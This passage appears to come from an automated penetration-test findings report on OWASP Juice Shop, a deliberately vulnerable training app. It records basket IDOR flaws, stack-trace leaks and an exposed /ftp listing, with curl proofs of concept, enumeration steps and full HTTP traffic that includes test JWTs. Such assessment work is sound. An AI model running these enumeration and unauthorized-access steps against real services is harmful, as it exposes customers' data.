      "Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyNSwidXNlcm5hbWUiOiIiLCJlbWFpbCI6Imlkb3IxQHRlc3QubG9jYWwiLCJwYXNzd29yZCI6ImRkMDA1MTBjOWM3NWE4NWQ5ZTQzZTE5MjBiMzFkOGU0Iiwicm9sZSI6ImN1c3RvbWVyIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IjAuMC4wLjAiLCJwcm9maWxlSW1hZ2UiOiIvYXNzZXRzL3B1YmxpYy9pbWFnZXMvdXBsb2Fkcy9kZWZhdWx0LnN2ZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyOTo1OS41NjIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyOTo1OS41NjIgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjo2LCJpYXQiOjE3OTQxOTE0MDJ9.OgSIuwNI2Qs0VBfV2v6wo74c6YXrDIoC04gaL8U2htz1tsz_32rKmoUpY5mIJ1IclkN6DbsnxebEgkm8NMef8fxvTWDMjLRipskgWT76bcHQpK6e1oDeUyauFY4ZII50o-X9uzrHOJ4BSxIYbwcm1B03YCH1c7hgW2EvF4Z3J-M",
      "Content-Length": "14",
      "Proxy-Connection": "Keep-Alive"
    }
  },
  "response": {
    "body": "{\"status\":\"success\",\"data\":{\"ProductId\":1,\"BasketId\":1,\"id\":1,\"quantity\":2,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"}}",
    "status": 200,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:30:23 GMT",
      "ETag": "W/\"9a-YbHVxB1ox9C2ZR/KTAxrHhPp2tg\"",
      "Vary": "Accept-Encoding",
      "Connection": "keep-alive",
      "Keep-Alive": "timeout=5",
      "Content-Type": "application/json; charset=utf-8",
      "X-Recruiting": "/#/jobs",
      "Content-Length": "154",
      "Feature-Policy": "payment 'self'",
      "X-Frame-Options": "SAMEORIGIN",
      "X-Content-Type-Options": "nosniff",
      "Access-Control-Allow-Origin": "*"
    }
  },
  "created_at": "2026-11-09 02:30:23.273619+00:00"
}
```

- Binding #63: proof, traffic #17450
DELETE /api/BasketItems/10 with customer JWT -> 200 deleting item owned by user26/basket 8

```text
{
  "id": 17450,
  "url": "http://juice:3000/api/BasketItems/10",
  "method": "DELETE",
  "status": 200,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/api/BasketItems/10",
    "body": "",
    "method": "DELETE",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "User-Agent": "curl/8.14.1",
      "Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyNSwidXNlcm5hbWUiOiIiLCJlbWFpbCI6Imlkb3IxQHRlc3QubG9jYWwiLCJwYXNzd29yZCI6ImRkMDA1MTBjOWM3NWE4NWQ5ZTQzZTE5MjBiMzFkOGU0Iiwicm9sZSI6ImN1c3RvbWVyIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IjAuMC4wLjAiLCJwcm9maWxlSW1hZ2UiOiIvYXNzZXRzL3B1YmxpYy9pbWFnZXMvdXBsb2Fkcy9kZWZhdWx0LnN2ZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyOTo1OS41NjIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyOTo1OS41NjIgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjo2LCJpYXQiOjE3OTQxOTE0MDJ9.OgSIuwNI2Qs0VBfV2v6wo74c6YXrDIoC04gaL8U2htz1tsz_32rKmoUpY5mIJ1IclkN6DbsnxebEgkm8NMef8fxvTWDMjLRipskgWT76bcHQpK6e1oDeUyauFY4ZII50o-X9uzrHOJ4BSxIYbwcm1B03YCH1c7hgW2EvF4Z3J-M",
      "Proxy-Connection": "Keep-Alive"
    }
  },
  "response": {
    "body": "{\"status\":\"success\",\"data\":{}}",
    "status": 200,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:31:45 GMT",
      "ETag": "W/\"1e-/3vWFKUu6vRwhSyyyQNEIl/D/6U\"",
      "Vary": "Accept-Encoding",
      "Connection": "keep-alive",
      "Keep-Alive": "timeout=5",
      "Content-Type": "application/json; charset=utf-8",
      "X-Recruiting": "/#/jobs",
      "Content-Length": "30",
      "Feature-Policy": "payment 'self'",
      "X-Frame-Options": "SAMEORIGIN",
      "X-Content-Type-Options": "nosniff",
      "Access-Control-Allow-Origin": "*"
    }
  },
  "created_at": "2026-11-09 02:31:45.808828+00:00"
}
```

- Binding #64: verification, traffic #17451
User26's /api/BasketItems listing after deletion no longer contains item 10

```text
{
  "id": 17451,
  "url": "http://juice:3000/api/BasketItems",
  "method": "GET",
  "status": 200,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/api/BasketItems",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "User-Agent": "curl/8.14.1",
      "Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyNiwidXNlcm5hbWUiOiIiLCJlbWFpbCI6Imlkb3IyQHRlc3QubG9jYWwiLCJwYXNzd29yZCI6ImRkMDA1MTBjOWM3NWE4NWQ5ZTQzZTE5MjBiMzFkOGU0Iiwicm9sZSI6ImFkbWluIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IjAuMC4wLjAiLCJwcm9maWxlSW1hZ2UiOiIvYXNzZXRzL3B1YmxpYy9pbWFnZXMvdXBsb2Fkcy9kZWZhdWx0QWRtaW4ucG5nIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTExLTA5IDAyOjMwOjQ4LjU5NSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTExLTA5IDAyOjMwOjQ4LjU5NSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjgsImlhdCI6MTc5NDE5MTQ1M30.ZTUX58oPKqaDItQDGfU6OwmNZjjkm394DwhntSQxKcnlioVqn000ScpleScZxGJ-Cs6lMp2J6Eqe3060KVH8PK3oHBiCsH6mFAP8VDgL0dnYulAT9lhppkfQrwusHYN30piLfOa1yLb8p6jjylrCyI_Ce4szNiY4o24yGEgtZZc",
      "Proxy-Connection": "Keep-Alive"
    }
  },
  "response": {
    "body": "{\"status\":\"success\",\"data\":[{\"ProductId\":1,\"BasketId\":1,\"id\":1,\"quantity\":2,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"},{\"ProductId\":2,\"BasketId\":1,\"id\":2,\"quantity\":3,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"},{\"ProductId\":3,\"BasketId\":1,\"id\":3,\"quantity\":1,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"},{\"ProductId\":4,\"BasketId\":2,\"id\":4,\"quantity\":2,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"},{\"ProductId\":4,\"BasketId\":3,\"id\":5,\"quantity\":1,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"},{\"ProductId\":4,\"BasketId\":4,\"id\":6,\"quantity\":2,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"},{\"ProductId\":3,\"BasketId\":5,\"id\":7,\"quantity\":5,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"},{\"ProductId\":4,\"BasketId\":5,\"id\":8,\"quantity\":2,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"}]}",
    "status": 200,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:31:45 GMT",
      "ETag": "W/\"415-qHsnCFTuWat2fFvx9Wk3ZTaAbA0\"",
      "Vary": "Accept-Encoding",
      "Connection": "keep-alive",
      "Keep-Alive": "timeout=5",
      "Content-Type": "application/json; charset=utf-8",
      "X-Recruiting": "/#/jobs",
      "Content-Length": "1045",
      "Feature-Policy": "payment 'self'",
      "X-Frame-Options": "SAMEORIGIN",
      "X-Content-Type-Options": "nosniff",
      "Access-Control-Allow-Origin": "*"
    }
  },
  "created_at": "2026-11-09 02:31:45.875138+00:00"
}
```


### #685 — IDOR: any authenticated user can read any other user's shopping basket via GET /rest/basket/{id}

- **Severity:** high
- **State:** confirmed
- **From intent:** Test broken access control and IDOR at http://juice:3000 by enumerating basket and order IDs (/rest/basket/{id}, /api/Baskets, /api/Orders), user objects (/api/Users/{id}, /rest/user/whoami), and admin-only endpoints with and without authentication to confirm unauthorized access to other users' data or privileged functionality.

GET /rest/basket/:id only verifies that a valid JWT is present; it never compares the JWT's basket id (bid) or user id with the requested basket. A newly registered customer (user id 25, JWT bid=6) can therefore read the seeded admin basket and every other basket by iterating the numeric id.

Observed with the customer JWT: GET /rest/basket/1 -> HTTP 200 with {"id":1,"UserId":1,"Products":[...]} (admin@juice-sh.op's cart contents, quantities and prices); /rest/basket/2 -> UserId 2; /rest/basket/3 -> UserId 3. The same request without an Authorization header returns 401 "UnauthorizedError: No Authorization header was found", proving authentication is required but authorization is not.

Impact: disclosure of other customers' cart contents, purchase intent and coupons; ids are sequential and trivially enumerable, so the whole customer base's baskets can be harvested.

**PoC:**

```
# 1) Register and log in as a normal customer (basket bid=6, user id=25)
curl -s -X POST http://juice:3000/api/Users -H 'Content-Type: application/json' \
  -d '{"email":"idor1@test.local","password":"Passw0rd!123","passwordRepeat":"Passw0rd!123","securityQuestion":{"id":1},"securityAnswer":"blue"}'
# -> 201 {"id":25,...}  Location: /api/Users/25
TOKEN=$(curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' \
  -d '{"email":"idor1@test.local","password":"Passw0rd!123"}' | python3 -c 'import json,sys;print(json.load(sys.stdin)["authentication"]["token"])')

# 2) Baseline: no auth -> 401
curl -s -o /dev/null -w '%{http_code}\n' http://juice:3000/rest/basket/1        # 401

# 3) IDOR: read admin's basket with the customer token
curl -s -H "Authorization: Bearer $TOKEN" http://juice:3000/rest/basket/1
# -> 200 {"status":"success","data":{"id":1,"coupon":null,"UserId":1,"Products":[{"id":1,"name":"Apple Juice (1000ml)",...}]}}
curl -s -H "Authorization: Bearer $TOKEN" http://juice:3000/rest/basket/2 | head -c 120
# -> 200 {"status":"success","data":{"id":2,...,"UserId":2,...}}
```

**Explicitly bound evidence (declared order):**
- Binding #65: baseline, traffic #17289
Anonymous GET /rest/basket/1 -> 401 No Authorization header (auth required)

```text
{
  "id": 17289,
  "url": "http://juice:3000/rest/basket/1",
  "method": "GET",
  "status": 401,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/rest/basket/1",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "User-Agent": "curl/8.14.1",
      "Proxy-Connection": "Keep-Alive"
    }
  },
  "response": {
    "body": "<html>\n  <head>\n    <meta charset='utf-8'> \n    <title>UnauthorizedError: No Authorization header was found</title>\n    <style>* {\n  margin: 0;\n  padding: 0;\n  outline: 0;\n}\n\nbody {\n  padding: 80px 100px;\n  font: 13px \"Helvetica Neue\", \"Lucida Grande\", \"Arial\";\n  background: #ECE9E9 -webkit-gradient(linear, 0% 0%, 0% 100%, from(#fff), to(#ECE9E9));\n  background: #ECE9E9 -moz-linear-gradient(top, #fff, #ECE9E9);\n  background-repeat: no-repeat;\n  color: #555;\n  -webkit-font-smoothing: antialiased;\n}\nh1, h2 {\n  font-size: 22px;\n  color: #343434;\n}\nh1 em, h2 em {\n  padding: 0 5px;\n  font-weight: normal;\n}\nh1 {\n  font-size: 60px;\n}\nh2 {\n  margin-top: 10px;\n}\nul li {\n  list-style: none;\n}\n#stacktrace {\n  margin-left: 60px;\n}\n</style>\n  </head>\n  <body>\n    <div id=\"wrapper\">\n      <h1>OWASP Juice Shop (Express ^4.22.1)</h1>\n      <h2><em>401</em> UnauthorizedError: No Authorization header was found</h2>\n      <ul id=\"stacktrace\"></ul>\n    </div>\n  </body>\n</html>\n",
    "status": 401,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:30:13 GMT",
      "Vary": "Accept-Encoding",
      "Connection": "keep-alive",
      "Keep-Alive": "timeout=5",
      "Content-Type": "text/html; charset=utf-8",
      "X-Recruiting": "/#/jobs",
      "Feature-Policy": "payment 'self'",
      "X-Frame-Options": "SAMEORIGIN",
      "Transfer-Encoding": "chunked",
      "X-Content-Type-Options": "nosniff",
      "Access-Control-Allow-Origin": "*"
    }
  },
  "created_at": "2026-11-09 02:30:13.587317+00:00"
}
```

- Binding #66: proof, traffic #17271
GET /rest/basket/1 with customer user25 JWT (bid=6) -> 200 returning basket id 1 belonging to UserId 1 (admin)

```text
{
  "id": 17271,
  "url": "http://juice:3000/rest/basket/1",
  "method": "GET",
  "status": 200,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/rest/basket/1",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "User-Agent": "curl/8.14.1",
      "Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyNSwidXNlcm5hbWUiOiIiLCJlbWFpbCI6Imlkb3IxQHRlc3QubG9jYWwiLCJwYXNzd29yZCI6ImRkMDA1MTBjOWM3NWE4NWQ5ZTQzZTE5MjBiMzFkOGU0Iiwicm9sZSI6ImN1c3RvbWVyIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IjAuMC4wLjAiLCJwcm9maWxlSW1hZ2UiOiIvYXNzZXRzL3B1YmxpYy9pbWFnZXMvdXBsb2Fkcy9kZWZhdWx0LnN2ZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyOTo1OS41NjIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMS0wOSAwMjoyOTo1OS41NjIgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjo2LCJpYXQiOjE3OTQxOTE0MDJ9.OgSIuwNI2Qs0VBfV2v6wo74c6YXrDIoC04gaL8U2htz1tsz_32rKmoUpY5mIJ1IclkN6DbsnxebEgkm8NMef8fxvTWDMjLRipskgWT76bcHQpK6e1oDeUyauFY4ZII50o-X9uzrHOJ4BSxIYbwcm1B03YCH1c7hgW2EvF4Z3J-M",
      "Proxy-Connection": "Keep-Alive"
    }
  },
  "response": {
    "body": "{\"status\":\"success\",\"data\":{\"id\":1,\"coupon\":null,\"UserId\":1,\"createdAt\":\"2026-11-09T02:28:54.177Z\",\"updatedAt\":\"2026-11-09T02:28:54.177Z\",\"Products\":[{\"id\":1,\"name\":\"Apple Juice (1000ml)\",\"description\":\"The all-time classic.\",\"price\":1.99,\"deluxePrice\":0.99,\"image\":\"apple_juice.jpg\",\"alternateImages\":[{\"file\":\"apple_juice-1x.avif\",\"format\":\"image/avif\",\"density\":\"1x\"},{\"file\":\"apple_juice-2x.avif\",\"format\":\"image/avif\",\"density\":\"2x\"},{\"file\":\"apple_juice-3x.avif\",\"format\":\"image/avif\",\"density\":\"3x\"}],\"createdAt\":\"2026-11-09T02:28:52.955Z\",\"updatedAt\":\"2026-11-09T02:28:52.955Z\",\"deletedAt\":null,\"BasketItem\":{\"ProductId\":1,\"BasketId\":1,\"id\":1,\"quantity\":2,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"}},{\"id\":2,\"name\":\"Orange Juice (1000ml)\",\"description\":\"Made from oranges hand-picked by Uncle Dittmeyer.\",\"price\":2.99,\"deluxePrice\":2.49,\"image\":\"orange_juice.jpg\",\"alternateImages\":[{\"file\":\"orange_juice-1x.avif\",\"format\":\"image/avif\",\"density\":\"1x\"},{\"file\":\"orange_juice-2x.avif\",\"format\":\"image/avif\",\"density\":\"2x\"},{\"file\":\"orange_juice-3x.avif\",\"format\":\"image/avif\",\"density\":\"3x\"}],\"createdAt\":\"2026-11-09T02:28:52.955Z\",\"updatedAt\":\"2026-11-09T02:28:52.955Z\",\"deletedAt\":null,\"BasketItem\":{\"ProductId\":2,\"BasketId\":1,\"id\":2,\"quantity\":3,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"}},{\"id\":3,\"name\":\"Eggfruit Juice (500ml)\",\"description\":\"Now with even more exotic flavour.\",\"price\":8.99,\"deluxePrice\":8.99,\"image\":\"eggfruit_juice.jpg\",\"alternateImages\":[{\"file\":\"eggfruit_juice-1x.avif\",\"format\":\"image/avif\",\"density\":\"1x\"},{\"file\":\"eggfruit_juice-2x.avif\",\"format\":\"image/avif\",\"density\":\"2x\"},{\"file\":\"eggfruit_juice-3x.avif\",\"format\":\"image/avif\",\"density\":\"3x\"}],\"createdAt\":\"2026-11-09T02:28:52.955Z\",\"updatedAt\":\"2026-11-09T02:28:52.955Z\",\"deletedAt\":null,\"BasketItem\":{\"ProductId\":3,\"BasketId\":1,\"id\":3,\"quantity\":1,\"createdAt\":\"2026-11-09T02:28:54.527Z\",\"updatedAt\":\"2026-11-09T02:28:54.527Z\"}}]}}",
    "status": 200,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:30:06 GMT",
      "ETag": "W/\"7ca-vhxhUI302cBKLGN0XhKghHe8Bhg\"",
      "Vary": "Accept-Encoding",
      "Connection": "keep-alive",
      "Keep-Alive": "timeout=5",
      "Content-Type": "application/json; charset=utf-8",
      "X-Recruiting": "/#/jobs",
      "Content-Length": "1994",
      "Feature-Policy": "payment 'self'",
      "X-Frame-Options": "SAMEORIGIN",
      "X-Content-Type-Options": "nosniff",
      "Access-Control-Allow-Origin": "*"
    }
  },
  "created_at": "2026-11-09 02:30:06.830558+00:00"
}
```


### #679 — Unhandled routes return HTTP 500 with full Express stack traces and internal filesystem paths

- **Severity:** low
- **State:** confirmed
- **From intent:** Enumerate and fingerprint the full attack surface of http://juice:3000 (OWASP Juice Shop 20.3.0): probe REST API paths (e.g. /api/Products, /rest/user/whoami, /api/Feedbacks, /rest/basket, /rest/admin/*), exposed static paths (/ftp/, /metrics, /robots.txt, /sitemap.xml, /.well-known), and analyze frontend JS bundles for hidden endpoints, recording discovered assets and unauthenticated behaviour as baseline facts.

Every unhandled/unknown route responds with HTTP 500 and a full HTML error page containing the Express version and a complete server-side JavaScript stack trace with absolute build paths. No authentication is required.

Examples observed:
- `GET /api/NonexistentEndpoint` -> 500 "Error: Unexpected path: /api/NonexistentEndpoint" with frames at /juice-shop/build/routes/angular.js:18:18, /juice-shop/build/lib/utils.js:239:26, /juice-shop/build/routes/verify.js:235:5, /juice-shop/build/lib/insecurity.js:218:5, and the bundled node_modules/express router layers.
- `GET /ftp/package.json.bak` -> 403 "Error: Only .md and .pdf files are allowed!" with /juice-shop/build/routes/fileServer.js:68:18 and the serve-index frames.
- `GET /rest/order-history` -> 500 "Error: Blocked illegal activity by ::ffff:172.19.0.2", leaking the internal container IP of the requesting peer and /juice-shop/build/routes/orderHistory.js:55:18.
- `GET /rest/products/1` and `GET /rest/chat` -> 500 "Unexpected path" with the same framework trace.

Impact: the stack traces disclose the application framework and exact version (Express ^4.22.1), the internal directory layout (/juice-shop/build/...), source file names and line numbers, and internal network addressing — directly useful for targeting file-system, route and dependency attacks. Unknown paths also return 500 instead of 404, confusing monitoring and client behaviour.

**PoC:**

```
curl -s -i http://juice:3000/api/NonexistentEndpoint | head -20
# HTTP/1.1 500 Internal Server Error
# <h1>OWASP Juice Shop (Express ^4.22.1)</h1>
# <h2><em>500</em> Error: Unexpected path: /api/NonexistentEndpoint</h2>
# <li>at /juice-shop/build/routes/angular.js:18:18</li>
# <li>at /juice-shop/build/lib/utils.js:239:26</li>
# <li>at /juice-shop/build/routes/verify.js:235:5</li>
# <li>at /juice-shop/build/lib/insecurity.js:218:5</li>

curl -s http://juice:3000/rest/order-history
# <h2><em>500</em> Error: Blocked illegal activity by ::ffff:172.19.0.2</h2>
# <li>at /juice-shop/build/routes/orderHistory.js:55:18</li>
```

**Explicitly bound evidence (declared order):**
- Binding #57: proof, traffic #17402
GET /api/NonexistentEndpoint 500 with Express version + /juice-shop/build stack trace

```text
{
  "id": 17402,
  "url": "http://juice:3000/api/NonexistentEndpoint",
  "method": "GET",
  "status": 500,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/api/NonexistentEndpoint",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "Connection": "keep-alive",
      "User-Agent": "python-httpx/0.28.1",
      "Accept-Encoding": "gzip, deflate, br, zstd"
    }
  },
  "response": {
    "body": "<html>\n  <head>\n    <meta charset='utf-8'> \n    <title>Error: Unexpected path: /api/NonexistentEndpoint</title>\n    <style>* {\n  margin: 0;\n  padding: 0;\n  outline: 0;\n}\n\nbody {\n  padding: 80px 100px;\n  font: 13px \"Helvetica Neue\", \"Lucida Grande\", \"Arial\";\n  background: #ECE9E9 -webkit-gradient(linear, 0% 0%, 0% 100%, from(#fff), to(#ECE9E9));\n  background: #ECE9E9 -moz-linear-gradient(top, #fff, #ECE9E9);\n  background-repeat: no-repeat;\n  color: #555;\n  -webkit-font-smoothing: antialiased;\n}\nh1, h2 {\n  font-size: 22px;\n  color: #343434;\n}\nh1 em, h2 em {\n  padding: 0 5px;\n  font-weight: normal;\n}\nh1 {\n  font-size: 60px;\n}\nh2 {\n  margin-top: 10px;\n}\nul li {\n  list-style: none;\n}\n#stacktrace {\n  margin-left: 60px;\n}\n</style>\n  </head>\n  <body>\n    <div id=\"wrapper\">\n      <h1>OWASP Juice Shop (Express ^4.22.1)</h1>\n      <h2><em>500</em> Error: Unexpected path: /api/NonexistentEndpoint</h2>\n      <ul id=\"stacktrace\"><li> &nbsp; &nbsp;at /juice-shop/build/routes/angular.js:18:18</li><li> &nbsp; &nbsp;at /juice-shop/build/lib/utils.js:239:26</li><li> &nbsp; &nbsp;at Layer.handle [as handle_request] (/juice-shop/node_modules/express/lib/router/layer.js:95:5)</li><li> &nbsp; &nbsp;at trim_prefix (/juice-shop/node_modules/express/lib/router/index.js:328:13)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/express/lib/router/index.js:286:9</li><li> &nbsp; &nbsp;at router.process_params (/juice-shop/node_modules/express/lib/router/index.js:346:12)</li><li> &nbsp; &nbsp;at next (/juice-shop/node_modules/express/lib/router/index.js:280:10)</li><li> &nbsp; &nbsp;at /juice-shop/build/routes/verify.js:235:5</li><li> &nbsp; &nbsp;at Layer.handle [as handle_request] (/juice-shop/node_modules/express/lib/router/layer.js:95:5)</li><li> &nbsp; &nbsp;at trim_prefix (/juice-shop/node_modules/express/lib/router/index.js:328:13)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/express/lib/router/index.js:286:9</li><li> &nbsp; &nbsp;at router.process_params (/juice-shop/node_modules/express/lib/router/index.js:346:12)</li><li> &nbsp; &nbsp;at next (/juice-shop/node_modules/express/lib/router/index.js:280:10)</li><li> &nbsp; &nbsp;at /juice-shop/build/lib/insecurity.js:218:5</li><li> &nbsp; &nbsp;at Layer.handle [as handle_request] (/juice-shop/node_modules/express/lib/router/layer.js:95:5)</li><li> &nbsp; &nbsp;at trim_prefix (/juice-shop/node_modules/express/lib/router/index.js:328:13)</li></ul>\n    </div>\n  </body>\n</html>\n",
    "status": 500,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:31:00 GMT",
      "Vary": "Accept-Encoding",
      "Connection": "keep-alive",
      "Keep-Alive": "timeout=5",
      "Content-Type": "text/html; charset=utf-8",
      "X-Recruiting": "/#/jobs",
      "Feature-Policy": "payment 'self'",
      "X-Frame-Options": "SAMEORIGIN",
      "Content-Encoding": "br",
      "Transfer-Encoding": "chunked",
      "X-Content-Type-Options": "nosniff",
      "Access-Control-Allow-Origin": "*"
    }
  },
  "created_at": "2026-11-09 02:31:00.429406+00:00"
}
```

- Binding #58: supporting, traffic #17278
GET /ftp/package.json.bak 403 with fileServer.js stack trace (supporting example)

```text
{
  "id": 17278,
  "url": "http://juice:3000/ftp/package.json.bak",
  "method": "GET",
  "status": 403,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/ftp/package.json.bak",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "Connection": "keep-alive",
      "User-Agent": "python-httpx/0.28.1",
      "Accept-Encoding": "gzip, deflate, br, zstd"
    }
  },
  "response": {
    "body": "<html>\n  <head>\n    <meta charset='utf-8'> \n    <title>Error: Only .md and .pdf files are allowed!</title>\n    <style>* {\n  margin: 0;\n  padding: 0;\n  outline: 0;\n}\n\nbody {\n  padding: 80px 100px;\n  font: 13px \"Helvetica Neue\", \"Lucida Grande\", \"Arial\";\n  background: #ECE9E9 -webkit-gradient(linear, 0% 0%, 0% 100%, from(#fff), to(#ECE9E9));\n  background: #ECE9E9 -moz-linear-gradient(top, #fff, #ECE9E9);\n  background-repeat: no-repeat;\n  color: #555;\n  -webkit-font-smoothing: antialiased;\n}\nh1, h2 {\n  font-size: 22px;\n  color: #343434;\n}\nh1 em, h2 em {\n  padding: 0 5px;\n  font-weight: normal;\n}\nh1 {\n  font-size: 60px;\n}\nh2 {\n  margin-top: 10px;\n}\nul li {\n  list-style: none;\n}\n#stacktrace {\n  margin-left: 60px;\n}\n</style>\n  </head>\n  <body>\n    <div id=\"wrapper\">\n      <h1>OWASP Juice Shop (Express ^4.22.1)</h1>\n      <h2><em>403</em> Error: Only .md and .pdf files are allowed!</h2>\n      <ul id=\"stacktrace\"><li> &nbsp; &nbsp;at verify (/juice-shop/build/routes/fileServer.js:68:18)</li><li> &nbsp; &nbsp;at /juice-shop/build/routes/fileServer.js:52:13</li><li> &nbsp; &nbsp;at Layer.handle [as handle_request] (/juice-shop/node_modules/express/lib/router/layer.js:95:5)</li><li> &nbsp; &nbsp;at trim_prefix (/juice-shop/node_modules/express/lib/router/index.js:328:13)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/express/lib/router/index.js:286:9</li><li> &nbsp; &nbsp;at param (/juice-shop/node_modules/express/lib/router/index.js:365:14)</li><li> &nbsp; &nbsp;at param (/juice-shop/node_modules/express/lib/router/index.js:376:14)</li><li> &nbsp; &nbsp;at router.process_params (/juice-shop/node_modules/express/lib/router/index.js:421:3)</li><li> &nbsp; &nbsp;at next (/juice-shop/node_modules/express/lib/router/index.js:280:10)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/serve-index/index.js:149:39</li><li> &nbsp; &nbsp;at FSReqCallback.oncomplete (node:fs:199:5)</li></ul>\n    </div>\n  </body>\n</html>\n",
    "status": 403,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:30:08 GMT",
      "Vary": "Accept-Encoding",
      "Connection": "keep-alive",
      "Keep-Alive": "timeout=5",
      "Content-Type": "text/html; charset=utf-8",
      "X-Recruiting": "/#/jobs",
      "Feature-Policy": "payment 'self'",
      "X-Frame-Options": "SAMEORIGIN",
      "Content-Encoding": "br",
      "Transfer-Encoding": "chunked",
      "X-Content-Type-Options": "nosniff",
      "Access-Control-Allow-Origin": "*"
    }
  },
  "created_at": "2026-11-09 02:30:08.600806+00:00"
}
```


### #678 — Public /ftp directory listing exposes confidential "do not distribute" acquisitions document and sensitive file inventory

- **Severity:** medium
- **State:** confirmed
- **From intent:** Enumerate and fingerprint the full attack surface of http://juice:3000 (OWASP Juice Shop 20.3.0): probe REST API paths (e.g. /api/Products, /rest/user/whoami, /api/Feedbacks, /rest/basket, /rest/admin/*), exposed static paths (/ftp/, /metrics, /robots.txt, /sitemap.xml, /.well-known), and analyze frontend JS bundles for hidden endpoints, recording discovered assets and unauthenticated behaviour as baseline facts.

The `/ftp` directory (disallowed only by robots.txt) is served by Express `serve-index` with directory listing enabled, so an unauthenticated visitor gets a complete inventory of files that are meant for internal use, and the `.md`/`.pdf`-only download filter still lets confidential documents be retrieved.

Listing (`GET /ftp/`, HTTP 200, "listing directory /ftp/"):
acquisitions.md, announcement_encrypted.md, coupons_2013.md.bak, eastere.gg, encrypt.pyc, incident-support.kdbx, legal.md, package-lock.json.bak, package.json.bak, quarantine, suspicious_errors.yml.

`GET /ftp/acquisitions.md` (HTTP 200, text/markdown) returns a document whose first lines are "# Planned Acquisitions / > This document is confidential! Do not distribute!" and which describes planned competitor acquisitions that "will have a significant stock market impact" — i.e. material non-public information served to anonymous users.

The listing additionally advertises a KeePass database (`incident-support.kdbx`), a Python bytecode artifact (`encrypt.pyc`), dependency manifests (`package.json.bak`, `package-lock.json.bak`), an Easter egg file and a `quarantine/` folder containing four `juicy_malware_*.url` files — all high-value targets for follow-up attacks even though direct download of the non-.md/.pdf files currently returns 403 "Only .md and .pdf files are allowed!".

